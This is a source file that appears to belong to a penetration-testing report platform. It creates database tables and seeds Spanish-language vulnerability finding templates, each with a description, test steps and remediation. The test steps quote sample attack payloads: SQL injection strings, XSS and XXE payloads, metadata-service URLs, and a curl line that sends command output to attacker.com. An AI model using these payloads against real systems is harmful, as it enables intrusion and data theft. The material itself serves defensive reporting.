    platform ENUM('linux','windows','cross'),
    language ENUM('bash','powershell','python','batch'),
    content LONGTEXT,
    mitre_ids JSON,
    related_tools JSON,
    tags JSON,
    notes TEXT,
    severity ENUM('info','low','medium','high','critical'),
    script_type ENUM('detection','exploitation','enum','privesc','persistence','lateral','exfil','wireless'),
    hidden TINYINT(1) NOT NULL DEFAULT 0,
    updated_by VARCHAR(36),
    updated_at DATETIME NOT NULL DEFAULT CURRENT_TIMESTAMP,
    FOREIGN KEY (updated_by) REFERENCES users(id) ON DELETE SET NULL
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  // ── Notas personales ──────────────────────────────────────────────────────
  await qRun(`CREATE TABLE IF NOT EXISTS notes (
    id          VARCHAR(36)  NOT NULL PRIMARY KEY,
    user_id     VARCHAR(36)  NOT NULL,
    title       VARCHAR(255) NOT NULL,
    content     LONGTEXT,
    tags        JSON,
    is_pinned   TINYINT(1)   NOT NULL DEFAULT 0,
    engagement_id VARCHAR(36) DEFAULT NULL,
    created_at  DATETIME     NOT NULL DEFAULT CURRENT_TIMESTAMP,
    updated_at  DATETIME     NOT NULL DEFAULT CURRENT_TIMESTAMP ON UPDATE CURRENT_TIMESTAMP,
    FOREIGN KEY (user_id) REFERENCES users(id) ON DELETE CASCADE,
    FOREIGN KEY (engagement_id) REFERENCES engagements(id) ON DELETE SET NULL
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  // ── Note shares ───────────────────────────────────────────────────────────
  await qRun(`CREATE TABLE IF NOT EXISTS note_shares (
    note_id    VARCHAR(36) NOT NULL,
    user_id    VARCHAR(36) NOT NULL,
    created_at DATETIME    NOT NULL DEFAULT CURRENT_TIMESTAMP,
    PRIMARY KEY (note_id, user_id),
    FOREIGN KEY (note_id) REFERENCES notes(id) ON DELETE CASCADE,
    FOREIGN KEY (user_id) REFERENCES users(id) ON DELETE CASCADE
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  // ── Papers (research vulnerability papers) ───────────────────────────────
  await qRun(`CREATE TABLE IF NOT EXISTS papers (
    id                  VARCHAR(36)   NOT NULL PRIMARY KEY,
    user_id             VARCHAR(36)   NOT NULL,
    title               VARCHAR(512)  NOT NULL DEFAULT '',
    template            VARCHAR(64)   NOT NULL DEFAULT 'blackhat',
    category            VARCHAR(64)   NOT NULL DEFAULT 'vuln_research',
    tags                VARCHAR(512)  DEFAULT '',
    authors             VARCHAR(512)  DEFAULT '',
    date                VARCHAR(64)   DEFAULT '',
    cve_id              VARCHAR(64)   DEFAULT NULL,
    advisory_url        VARCHAR(512)  DEFAULT NULL,
    cvss_vector         VARCHAR(255)  DEFAULT NULL,
    cvss_score          DECIMAL(3,1)  DEFAULT NULL,
    abstract_text       TEXT,
    introduction        TEXT,
    background          TEXT,
    threat_model        TEXT,
    methodology         TEXT,
    vuln_description    TEXT,
    root_cause          TEXT,
    impact              TEXT,
    evidence            TEXT,
    severity_section    TEXT,
    mitigations         TEXT,
    ethics              TEXT,
    conclusions         TEXT,
    references_text     TEXT,
    disclosure_timeline TEXT,
    appendices          TEXT,
    status              VARCHAR(32)   NOT NULL DEFAULT 'draft',
    created_at          DATETIME      NOT NULL DEFAULT CURRENT_TIMESTAMP,
    updated_at          DATETIME      NOT NULL DEFAULT CURRENT_TIMESTAMP ON UPDATE CURRENT_TIMESTAMP,
    FOREIGN KEY (user_id) REFERENCES users(id) ON DELETE CASCADE
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  // ── Saved Exploit-DB papers ───────────────────────────────────────────────
  await qRun(`CREATE TABLE IF NOT EXISTS saved_edb_papers (
    id          VARCHAR(36)   NOT NULL PRIMARY KEY,
    user_id     VARCHAR(36)   NOT NULL,
    edb_id      VARCHAR(32)   NOT NULL,
    title       VARCHAR(512)  NOT NULL DEFAULT '',
    author      VARCHAR(255)  DEFAULT '',
    edb_date    VARCHAR(32)   DEFAULT '',
    notes       TEXT,
    pdf_data    MEDIUMBLOB,
    saved_at    DATETIME      NOT NULL DEFAULT CURRENT_TIMESTAMP,
    FOREIGN KEY (user_id) REFERENCES users(id) ON DELETE CASCADE,
    UNIQUE KEY uq_user_edb (user_id, edb_id)
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  // ── Migración: engagements mode + tipos ampliados ─────────────────────────
  try {
    await qRun(`ALTER TABLE engagements ADD COLUMN mode VARCHAR(20) NOT NULL DEFAULT 'pentesting'`);
  } catch(e) { /* columna ya existe */ }
  try {
    await qRun(`ALTER TABLE engagements MODIFY COLUMN type VARCHAR(50) NOT NULL DEFAULT 'web_app'`);
  } catch(e) { /* ya migrado */ }
  try {
    await qRun(`ALTER TABLE engagements MODIFY COLUMN methodology VARCHAR(50) NOT NULL DEFAULT 'ptes'`);
  } catch(e) { /* ya migrado */ }
  try {
    await qRun(`ALTER TABLE engagements MODIFY COLUMN current_phase VARCHAR(50) DEFAULT 'planning'`);
  } catch(e) { /* ya migrado */ }
  // ── Migración: metadata por fase ─────────────────────────────────────────
  try {
    await qRun(`ALTER TABLE phases ADD COLUMN metadata TEXT NULL`);
  } catch(e) { /* columna ya existe */ }
  // ── Migración: operation_logs - campo outcome ─────────────────────────────
  try {
    await qRun(`ALTER TABLE operation_logs ADD COLUMN outcome VARCHAR(20) NULL`);
  } catch(e) { /* columna ya existe */ }
  // ── Migración: scope_items - enriquecimiento ──────────────────────────────
  try { await qRun(`ALTER TABLE scope_items ADD COLUMN os_type VARCHAR(30) NULL DEFAULT NULL`); } catch(_) {}
  try { await qRun(`ALTER TABLE scope_items ADD COLUMN pwned TINYINT(1) NOT NULL DEFAULT 0`); } catch(_) {}
  try { await qRun(`ALTER TABLE scope_items ADD COLUMN ports JSON NULL DEFAULT NULL`); } catch(_) {}
  try { await qRun(`ALTER TABLE scope_items ADD COLUMN vuln_summary TEXT NULL DEFAULT NULL`); } catch(_) {}
  // ── Migración: engagement_targets - agregar 'parrot' al ENUM os_type ─────
  try { await qRun(`ALTER TABLE engagement_targets MODIFY os_type ENUM('windows','windowsserver','linux','ubuntu','debian','kali','parrot','arch','fedora','redhat','macos','router','server','firewall','switch','printer','nas','iot','camera','android','ios','freebsd','other') NOT NULL DEFAULT 'other'`); } catch(_) {}

  // ── Migración: findings - ciclo de remediación y reprueba (retest) ───────
  try { await qRun(`ALTER TABLE findings ADD COLUMN remediation_due_date DATE NULL DEFAULT NULL`); } catch(_) {}
  try { await qRun(`ALTER TABLE findings ADD COLUMN initial_severity ENUM('critical','high','medium','low','info') NULL DEFAULT NULL`); } catch(_) {}
  try { await qRun(`ALTER TABLE findings ADD COLUMN retest_status ENUM('not_retested','passed','failed','partial') NOT NULL DEFAULT 'not_retested'`); } catch(_) {}
  try { await qRun(`ALTER TABLE findings ADD COLUMN retest_severity ENUM('critical','high','medium','low','info') NULL DEFAULT NULL`); } catch(_) {}
  try { await qRun(`ALTER TABLE findings ADD COLUMN retest_notes LONGTEXT NULL DEFAULT NULL`); } catch(_) {}
  try { await qRun(`ALTER TABLE findings ADD COLUMN retested_at DATETIME NULL DEFAULT NULL`); } catch(_) {}
  try { await qRun(`ALTER TABLE findings ADD COLUMN retested_by VARCHAR(36) NULL DEFAULT NULL`); } catch(_) {}
  try { await qRun(`ALTER TABLE findings ADD COLUMN risk_accepted_reason TEXT NULL DEFAULT NULL`); } catch(_) {}
  try { await qRun(`ALTER TABLE findings ADD COLUMN risk_accepted_by VARCHAR(36) NULL DEFAULT NULL`); } catch(_) {}
  try { await qRun(`ALTER TABLE findings ADD COLUMN risk_accepted_at DATETIME NULL DEFAULT NULL`); } catch(_) {}
  try { await qRun(`UPDATE findings SET initial_severity=severity WHERE initial_severity IS NULL`); } catch(_) {}

  // ── Registro de tiempo por fase y operador ───────────────────────────────
  await qRun(`CREATE TABLE IF NOT EXISTS time_entries (
    id VARCHAR(36) PRIMARY KEY,
    engagement_id VARCHAR(36) NOT NULL,
    phase_type VARCHAR(50) NULL,
    custom_phase_id VARCHAR(36) NULL,
    user_id VARCHAR(36),
    minutes INT NOT NULL DEFAULT 0,
    note VARCHAR(500) NULL,
    worked_on DATE NULL,
    created_at DATETIME NOT NULL DEFAULT CURRENT_TIMESTAMP,
    INDEX idx_te_eng (engagement_id),
    FOREIGN KEY (engagement_id) REFERENCES engagements(id) ON DELETE CASCADE
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  // ── Cobertura de metodología (checklist WSTG / PTES) por engagement ──────
  await qRun(`CREATE TABLE IF NOT EXISTS methodology_checks (
    id VARCHAR(36) PRIMARY KEY,
    engagement_id VARCHAR(36) NOT NULL,
    framework VARCHAR(20) NOT NULL,
    item_key VARCHAR(80) NOT NULL,
    status ENUM('pending','tested','not_applicable') NOT NULL DEFAULT 'pending',
    note VARCHAR(1000) NULL,
    updated_by VARCHAR(36),
    updated_at DATETIME NOT NULL DEFAULT CURRENT_TIMESTAMP ON UPDATE CURRENT_TIMESTAMP,
    UNIQUE KEY uniq_mc (engagement_id, framework, item_key),
    FOREIGN KEY (engagement_id) REFERENCES engagements(id) ON DELETE CASCADE
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  // ── Fases - notas y comandos por fase del engagement ─────────────────────
  await qRun(`CREATE TABLE IF NOT EXISTS engagement_phases (
    engagement_id VARCHAR(36) NOT NULL,
    phase         VARCHAR(50) NOT NULL,
    notes         TEXT,
    commands      TEXT,
    updated_at    DATETIME NOT NULL DEFAULT CURRENT_TIMESTAMP ON UPDATE CURRENT_TIMESTAMP,
    PRIMARY KEY (engagement_id, phase),
    FOREIGN KEY (engagement_id) REFERENCES engagements(id) ON DELETE CASCADE
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  // ── Seed finding templates built-in ──────────────────────────────────────
  const tplCount = await qRow("SELECT COUNT(*) AS c FROM finding_templates WHERE is_builtin=1");
  {
    // Siembra idempotente: inserta los templates builtin que falten (por título).
    // Así una DB nueva los recibe todos, y una existente recibe los nuevos sin duplicar.
    const tpls = [
      { title:"SQL Injection", category:"Injection", severity:"critical", cwe_id:"CWE-89", cwe_name:"Improper Neutralization of Special Elements used in an SQL Command", owasp:"A03:2021 - Injection", cvss:"CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H", score:9.8,
        desc:"La aplicación construye consultas SQL concatenando directamente datos controlados por el usuario sin sanitización ni parametrización. Esto permite a un atacante modificar la lógica de la consulta para extraer datos arbitrarios, eludir autenticación o ejecutar operaciones destructivas en la base de datos.",
        steps:"1. Identificar parámetros de entrada reflejados en consultas SQL (formularios de login, búsqueda, filtros).\n2. Enviar payload básico: ' OR 1=1-- para verificar la vulnerabilidad.\n3. Usar sqlmap o técnica manual para enumerar tablas: ' UNION SELECT NULL,table_name FROM information_schema.tables-- \n4. Extraer credenciales u otros datos sensibles.",
        rec:"Usar consultas parametrizadas (prepared statements) en todos los accesos a base de datos. Implementar ORM con consultas tipadas. Aplicar principio de mínimo privilegio en el usuario de base de datos. Validar y sanitizar toda entrada del usuario. Implementar WAF como capa adicional."},
      { title:"Cross-Site Scripting (XSS) Reflejado", category:"XSS", severity:"high", cwe_id:"CWE-79", cwe_name:"Improper Neutralization of Input During Web Page Generation", owasp:"A03:2021 - Injection", cvss:"CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N", score:6.1,
        desc:"La aplicación refleja datos de entrada del usuario en la respuesta HTML sin codificación adecuada, permitiendo la inyección y ejecución de código JavaScript arbitrario en el navegador de la víctima.",
        steps:"1. Identificar parámetros reflejados en la respuesta: ?q=test, campos de búsqueda, mensajes de error.\n2. Inyectar payload básico: <script>alert(1)</script>\n3. Probar bypass de filtros: <img src=x onerror=alert(1)>, <svg onload=alert(1)>\n4. Demostrar impacto: robo de cookies de sesión con document.cookie",
        rec:"Implementar encoding contextual de output: htmlEncode() para HTML, encodeURIComponent() para URLs, encodeForJS() para JavaScript. Usar Content Security Policy (CSP) estricto. Implementar HttpOnly y Secure flags en cookies. Validar y rechazar entradas con caracteres especiales innecesarios."},
      { title:"Server-Side Request Forgery (SSRF)", category:"SSRF", severity:"high", cwe_id:"CWE-918", cwe_name:"Server-Side Request Forgery", owasp:"A10:2021 - SSRF", cvss:"CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N", score:8.6,
        desc:"La aplicación acepta URLs controladas por el usuario para realizar solicitudes HTTP del lado del servidor. Un atacante puede abusar de esta funcionalidad para acceder a servicios internos no expuestos, leer metadata de instancias cloud (AWS IMDSv1, Azure IMDS) o escanear la red interna.",
        steps:"1. Identificar funcionalidades que realizan fetch/HTTP de URLs: webhooks, importación de recursos, preview de URLs.\n2. Probar con URL interna: http://127.0.0.1/admin, http://10.0.0.1:8080\n3. Probar metadata cloud: http://169.254.169.254/latest/meta-data/ (AWS)\n4. Usar Burp Collaborator o interactsh para detectar SSRF ciego.",
        rec:"Implementar allowlist estricta de dominios/IPs permitidos. Resolver y validar la IP de destino antes de realizar la solicitud (bloquear RFC1918, 127.0.0.0/8, 169.254.0.0/16). Usar IMDSv2 en AWS. Deshabilitar redireccionamientos automáticos. Ejecutar el componente de fetch en una red aislada."},
      { title:"Insecure Direct Object Reference (IDOR)", category:"Broken Access Control", severity:"high", cwe_id:"CWE-639", cwe_name:"Authorization Bypass Through User-Controlled Key", owasp:"A01:2021 - Broken Access Control", cvss:"CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N", score:6.5,
        desc:"La aplicación expone referencias directas a objetos internos (IDs, UUIDs, nombres de archivo) sin verificar que el usuario autenticado tiene autorización para acceder al recurso específico solicitado.",
        steps:"1. Autenticarse con usuario A, identificar ID de objeto en la respuesta (ej: /api/facturas/1234).\n2. Cambiar el ID al de otro usuario (ej: /api/facturas/1235) sin cambiar el token de autenticación.\n3. Si la respuesta devuelve datos del otro usuario, la vulnerabilidad está confirmada.\n4. Enumerar IDs para mapear objetos accesibles.",
        rec:"Implementar autorización a nivel de objeto en cada endpoint: verificar que req.user.id === recurso.owner_id. Usar UUIDs aleatorios en vez de IDs secuenciales. Implementar middleware de autorización centralizado. Auditar todos los endpoints de API con herramientas automatizadas de autorización."},
      { title:"Authentication Bypass", category:"Authentication", severity:"critical", cwe_id:"CWE-287", cwe_name:"Improper Authentication", owasp:"A07:2021 - Identification and Authentication Failures", cvss:"CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H", score:9.8,
        desc:"El mecanismo de autenticación de la aplicación puede ser eludido sin credenciales válidas, permitiendo a un atacante acceder a funcionalidades protegidas o suplantación de identidad.",
        steps:"1. Analizar el flujo de autenticación (tokens, cookies, parámetros de sesión).\n2. Intentar manipulación de tokens JWT: cambiar algoritmo a 'none', modificar claims sin firma válida.\n3. Probar bypass de lógica: omitir pasos del flujo MFA, manipular estado de sesión.\n4. Verificar acceso a endpoints protegidos sin token.",
        rec:"Usar librerías de autenticación probadas. Validar firma de JWT con algoritmo fijo (nunca 'none'). Implementar MFA robusto. Invalidar sesiones en el servidor al logout. Usar tokens de sesión con entropía suficiente (≥128 bits). Implementar rate limiting en endpoints de autenticación."},
      { title:"Command Injection", category:"Injection", severity:"critical", cwe_id:"CWE-78", cwe_name:"Improper Neutralization of Special Elements used in an OS Command", owasp:"A03:2021 - Injection", cvss:"CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H", score:9.8,
        desc:"La aplicación pasa datos controlados por el usuario a funciones de ejecución de comandos del sistema operativo sin sanitización adecuada, permitiendo la ejecución de comandos arbitrarios con los privilegios del proceso de la aplicación.",
        steps:"1. Identificar funcionalidades que interactúan con el SO: ping, whois, conversión de archivos, generación de imágenes.\n2. Inyectar separadores de comandos: ; id, && id, | id, `id`\n3. Probar caracteres especiales de shell: $(), <>|;\n4. Exfiltrar datos con: ; curl http://attacker.com/$(whoami)",
        rec:"Nunca pasar datos de usuario a exec(), system(), popen() o equivalentes. Si se requiere llamar al SO, usar APIs de librería nativas (ej: libpng en vez de llamar a convert). Usar allowlists estrictas de caracteres permitidos. Ejecutar la aplicación con el menor privilegio posible."},
      { title:"XML External Entity (XXE) Injection", category:"Injection", severity:"high", cwe_id:"CWE-611", cwe_name:"Improper Restriction of XML External Entity Reference", owasp:"A05:2021 - Security Misconfiguration", cvss:"CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:L", score:8.2,
        desc:"El parser XML de la aplicación está configurado para procesar entidades externas, permitiendo a un atacante leer archivos del sistema, realizar peticiones SSRF o causar denegación de servicio mediante ataques de expansión de entidades (Billion Laughs).",
        steps:"1. Identificar endpoints que aceptan XML: uploads, SOAP, configuraciones, exportaciones.\n2. Inyectar payload XXE básico para leer /etc/passwd:\n<!DOCTYPE x [<!ENTITY xxe SYSTEM 'file:///etc/passwd'>]><root>&xxe;</root>\n3. Probar XXE a través de SSRF: SYSTEM 'http://169.254.169.254/'\n4. Intentar XXE ciego con out-of-band: SYSTEM 'http://collaborator/'",
        rec:"Deshabilitar completamente el procesamiento de DTD/entidades externas en el parser XML. Usar parsers seguros por defecto (defusedxml en Python, FEATURE_SECURE_PROCESSING en Java). Actualizar librerías XML a versiones parcheadas. Considerar usar JSON en vez de XML donde sea posible."},
      { title:"Sensitive Data Exposure", category:"Cryptography", severity:"high", cwe_id:"CWE-200", cwe_name:"Exposure of Sensitive Information to an Unauthorized Actor", owasp:"A02:2021 - Cryptographic Failures", cvss:"CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N", score:7.5,
        desc:"La aplicación transmite o almacena datos sensibles (contraseñas, tokens, PII, datos de tarjetas) sin cifrado adecuado o con algoritmos débiles, exponiendo la información a actores no autorizados.",
        steps:"1. Analizar tráfico HTTP/S con Burp Suite para detectar datos sensibles en texto plano.\n2. Verificar headers de seguridad: HSTS, Secure flag en cookies.\n3. Revisar fuente de la página y comentarios HTML.\n4. Analizar respuestas de API para datos sensibles innecesarios en JSON.",
        rec:"Implementar TLS 1.2+ en todos los endpoints. Habilitar HSTS. Cifrar datos sensibles en reposo (AES-256). Usar hashing robusto para contraseñas (bcrypt, Argon2id). Implementar principio de mínima exposición de datos en APIs. No incluir datos sensibles en logs."},
      { title:"Security Misconfiguration", category:"Configuration", severity:"medium", cwe_id:"CWE-16", cwe_name:"Configuration", owasp:"A05:2021 - Security Misconfiguration", cvss:"CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N", score:6.5,
        desc:"La aplicación o su infraestructura presenta configuraciones inseguras por defecto: servicios innecesarios habilitados, headers de seguridad ausentes, stack traces expuestos, credenciales por defecto, o permisos incorrectos.",
        steps:"1. Escanear con Nikto, nuclei o OWASP ZAP para configuraciones comunes.\n2. Verificar headers de seguridad: X-Frame-Options, X-Content-Type-Options, CSP, HSTS.\n3. Buscar rutas de administración expuestas: /admin, /phpinfo.php, /.git/\n4. Verificar mensajes de error detallados y stack traces.",
        rec:"Hardening del servidor web: deshabilitar directory listing, eliminar páginas de error por defecto. Implementar todos los security headers. Remover componentes y funcionalidades no utilizadas. Revisar permisos de archivos y directorios. Implementar proceso de hardening documentado para deployments."},
      { title:"Broken Access Control", category:"Authorization", severity:"critical", cwe_id:"CWE-284", cwe_name:"Improper Access Control", owasp:"A01:2021 - Broken Access Control", cvss:"CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H", score:8.8,
        desc:"La aplicación no implementa correctamente los controles de acceso, permitiendo a usuarios acceder a funcionalidades o datos fuera de sus permisos asignados, incluyendo funciones administrativas.",
        steps:"1. Mapear todos los roles y permisos de la aplicación.\n2. Con usuario de bajo privilegio, intentar acceder a endpoints/funciones de admin.\n3. Manipular tokens JWT para escalar privilegios (cambiar role en payload).\n4. Forzar navegación directa a URLs protegidas omitiendo la UI.",
        rec:"Implementar modelo de control de acceso centralizado basado en roles (RBAC). Validar permisos en el servidor en cada request, nunca confiar en validaciones del cliente. Denegar acceso por defecto, otorgar permisos explícitamente. Registrar y alertar intentos de acceso no autorizado. Implementar pruebas automatizadas de autorización."},
      { title:"Path Traversal", category:"File Access", severity:"high", cwe_id:"CWE-22", cwe_name:"Improper Limitation of a Pathname to a Restricted Directory", owasp:"A01:2021 - Broken Access Control", cvss:"CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N", score:7.5,
        desc:"La aplicación usa datos controlados por el usuario para construir rutas de archivos sin validación adecuada, permitiendo a un atacante acceder a archivos fuera del directorio permitido usando secuencias de traversal (../).",
        steps:"1. Identificar parámetros que referencian archivos: ?file=, ?path=, ?template=\n2. Inyectar payloads de traversal: ../../../etc/passwd, ..\\..\\..\\windows\\win.ini\n3. Probar encodings: %2e%2e%2f, %252e%252e%252f (doble encoding)\n4. En uploads, enviar filename: ../../important_file.php",
        rec:"Usar funciones de resolución de paths seguros y verificar que el path resuelto comienza con el directorio base esperado. Usar allowlist de nombres de archivo/extensiones. Almacenar archivos con nombres generados internamente, no nombres del usuario. Implementar chroot o containers para limitar el filesystem accesible."},
      { title:"Weak Password Policy", category:"Authentication", severity:"medium", cwe_id:"CWE-521", cwe_name:"Weak Password Requirements", owasp:"A07:2021 - Identification and Authentication Failures", cvss:"CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H", score:8.1,
        desc:"La aplicación no impone una política de contraseñas suficientemente robusta, permitiendo contraseñas cortas, simples o previamente comprometidas, facilitando ataques de fuerza bruta o credential stuffing.",
        steps:"1. Crear cuenta con contraseñas débiles: '123456', 'password', 'admin123'\n2. Verificar si acepta contraseñas de menos de 8 caracteres.\n3. Probar si bloquea contraseñas de listas de breaches (Have I Been Pwned).\n4. Verificar ausencia de MFA o su carácter opcional.",
        rec:"Requerir mínimo 12 caracteres, combinación de mayúsculas, minúsculas, números y caracteres especiales. Implementar verificación contra listas de contraseñas comprometidas (HIBP API). Implementar MFA obligatorio para roles privilegiados. Limitar intentos de login (5 intentos → bloqueo 15 min). Alertar al usuario sobre logins desde IPs/dispositivos nuevos."},
      { title:"Cross-Site Request Forgery (CSRF)", category:"CSRF", severity:"medium", cwe_id:"CWE-352", cwe_name:"Cross-Site Request Forgery", owasp:"A01:2021 - Broken Access Control", cvss:"CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N", score:6.5,
        desc:"La aplicación no implementa protección CSRF en endpoints con acciones de estado (POST/PUT/DELETE), permitiendo a un atacante inducir a un usuario autenticado a realizar acciones no intencionadas a través de un sitio malicioso.",
        steps:"1. Identificar formularios/peticiones sin token CSRF.\n2. Crear página HTML maliciosa con auto-submit form apuntando al endpoint vulnerable.\n3. Verificar si la acción se ejecuta cuando un usuario autenticado visita la página maliciosa.\n4. Confirmar ausencia del header Origin/Referer validation.",
        rec:"Implementar tokens CSRF sincronizados (doble submit cookie o server-side token). Verificar header Origin/Referer. Usar SameSite=Strict o SameSite=Lax en cookies de sesión. Requerir autenticación adicional (re-ingreso de contraseña) para acciones críticas. Usar APIs JSON (no aceptan cross-origin POSTs de formularios HTML)."},
      { title:"Subdomain Takeover", category:"Infrastructure", severity:"high", cwe_id:"CWE-350", cwe_name:"Reliance on Reverse DNS Resolution for a Security-Critical Action", owasp:"A05:2021 - Security Misconfiguration", cvss:"CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N", score:8.1,
        desc:"Un subdominio de la organización apunta (CNAME) a un servicio externo (GitHub Pages, S3, Heroku, etc.) que ya no está siendo utilizado. Un atacante puede reclamar ese servicio externo y controlar el contenido servido bajo el subdominio legítimo.",
        steps:"1. Enumerar subdominios con amass, subfinder, assetfinder.\n2. Verificar registros CNAME que apuntan a servicios cloud.\n3. Comprobar si el servicio externo está activo o puede ser reclamado.\n4. Intentar reclamar el servicio externo (ej: crear repositorio GitHub Pages con el mismo nombre).",
        rec:"Auditar periódicamente todos los registros DNS de la organización. Eliminar registros DNS apuntando a recursos externos al deshabilitar servicios. Implementar proceso de offboarding que incluya limpieza de DNS. Monitorear continuamente subdominios con herramientas automatizadas (nuclei templates de takeover)."},
      { title:"Deserialization Insegura", category:"Deserialization", severity:"critical", cwe_id:"CWE-502", cwe_name:"Deserialization of Untrusted Data", owasp:"A08:2021 - Software and Data Integrity Failures", cvss:"CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H", score:8.1,
        desc:"La aplicación deserializa datos controlados por el usuario sin validación, permitiendo a un atacante modificar el estado del objeto deserializado o ejecutar código arbitrario (RCE) mediante gadget chains de la librería de clases del runtime.",
        steps:"1. Identificar datos serializados: cookies Base64 que comienzan con 'rO0AB' (Java), 'a:' (PHP), '\\x80\\x04' (Python pickle).\n2. Modificar el objeto serializado para cambiar campos como isAdmin, userId.\n3. Usar ysoserial (Java) para generar gadget chains de RCE.\n4. Explotar mediante pickle.loads() en Python con payload de ejecución de comandos.",
        rec:"Nunca deserializar datos controlados por el usuario. Usar formatos de datos simples (JSON, XML con schema) en vez de serialización nativa. Si se requiere serialización, firmar criptográficamente los datos antes de deserializar. Implementar ObjectInputStream personalizado que solo acepte clases en allowlist (Java). Ejecutar en sandbox con mínimos privilegios."},
      // ── Templates community adicionales: Active Directory, IoT, Mobile ──
      { title:"Kerberoasting", category:"Active Directory", severity:"high", cwe_id:"CWE-522", cwe_name:"Insufficiently Protected Credentials", owasp:"MITRE ATT&CK T1558.003", cvss:"CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N", score:6.5,
        desc:"Cuentas de servicio con SPN registrado permiten a cualquier usuario del dominio solicitar un ticket de servicio (TGS) cifrado con el hash de la contraseña de la cuenta. Ese ticket se puede crackear offline, y como las cuentas de servicio suelen tener contraseñas débiles y privilegios altos, deriva en compromiso del dominio.",
        steps:"1. Con cualquier cuenta de dominio, enumerar SPNs: GetUserSPNs.py o Rubeus.exe kerberoast.\n2. Solicitar los TGS de las cuentas con SPN.\n3. Crackear los tickets offline con hashcat (modo 13100).\n4. Reutilizar las credenciales para moverse lateralmente o escalar.",
        rec:"Usar cuentas de servicio gestionadas (gMSA) con contraseñas aleatorias de 120+ caracteres rotadas automáticamente. Contraseñas largas y aleatorias en las cuentas de servicio restantes. Forzar AES en vez de RC4. Monitorear solicitudes masivas de TGS (evento 4769). Aplicar mínimo privilegio."},
      { title:"AS-REP Roasting", category:"Active Directory", severity:"high", cwe_id:"CWE-522", cwe_name:"Insufficiently Protected Credentials", owasp:"MITRE ATT&CK T1558.004", cvss:"CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N", score:7.5,
        desc:"Cuentas con la opción 'no requerir preautenticación Kerberos' (DONT_REQ_PREAUTH) permiten a un atacante no autenticado solicitar un AS-REP cifrado con el hash de la contraseña del usuario, crackeable offline.",
        steps:"1. Enumerar cuentas sin preautenticación: GetNPUsers.py o Rubeus.exe asreproast.\n2. Obtener los hashes AS-REP.\n3. Crackear offline con hashcat (modo 18200).\n4. Usar las credenciales para acceso inicial al dominio.",
        rec:"Deshabilitar 'no requerir preautenticación' en todas las cuentas (revisar userAccountControl). Aplicar contraseñas robustas. Auditar periódicamente cuentas con DONT_REQ_PREAUTH. Monitorear eventos 4768 con cifrado RC4."},
      { title:"Envenenamiento LLMNR/NBT-NS", category:"Active Directory", severity:"high", cwe_id:"CWE-300", cwe_name:"Channel Accessible by Non-Endpoint", owasp:"MITRE ATT&CK T1557.001", cvss:"CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N", score:8.1,
        desc:"Cuando la resolución DNS falla, Windows recurre a LLMNR y NBT-NS, protocolos de broadcast sin autenticación. Un atacante en el segmento de red puede responder esas consultas y capturar hashes NetNTLMv2, o relayarlos a otros hosts para ejecución remota.",
        steps:"1. En la red interna, ejecutar Responder para envenenar LLMNR/NBT-NS y capturar hashes.\n2. Crackear los NetNTLMv2 con hashcat (modo 5600), o\n3. Relayar con ntlmrelayx.py a hosts sin firma SMB para obtener sesión.\n4. Ejecutar comandos o volcar SAM en el host objetivo.",
        rec:"Deshabilitar LLMNR (GPO) y NBT-NS en todas las interfaces. Habilitar firma SMB obligatoria. Segmentar la red y restringir broadcast. Implementar detección de Responder."},
      { title:"Credenciales por defecto en dispositivo IoT", category:"IoT", severity:"critical", cwe_id:"CWE-1392", cwe_name:"Use of Default Credentials", owasp:"OWASP IoT I1: Weak, Guessable, or Hardcoded Passwords", cvss:"CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H", score:9.8,
        desc:"El dispositivo IoT expone interfaces de administración (web, Telnet, SSH) con credenciales por defecto de fábrica documentadas públicamente, permitiendo el control total del dispositivo por cualquier atacante con acceso de red.",
        steps:"1. Identificar el dispositivo y modelo (banner, Shodan, fingerprinting).\n2. Buscar credenciales por defecto del fabricante (admin/admin, root/root, listas públicas).\n3. Acceder al panel web / Telnet / SSH con esas credenciales.\n4. Verificar control del dispositivo (config, firmware, red).",
        rec:"Forzar cambio de contraseña en el primer arranque. Eliminar credenciales de fábrica hardcodeadas. Deshabilitar servicios de administración innecesarios (Telnet). Aislar los dispositivos IoT en una VLAN separada. Proceso de hardening y actualización de firmware."},
      { title:"Firmware sin cifrar / extracción por hardware", category:"IoT", severity:"high", cwe_id:"CWE-1191", cwe_name:"On-Chip Debug and Test Interface With Improper Access Control", owasp:"OWASP IoT I9: Insecure Default Settings", cvss:"CVSS:3.1/AV:P/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N", score:6.8,
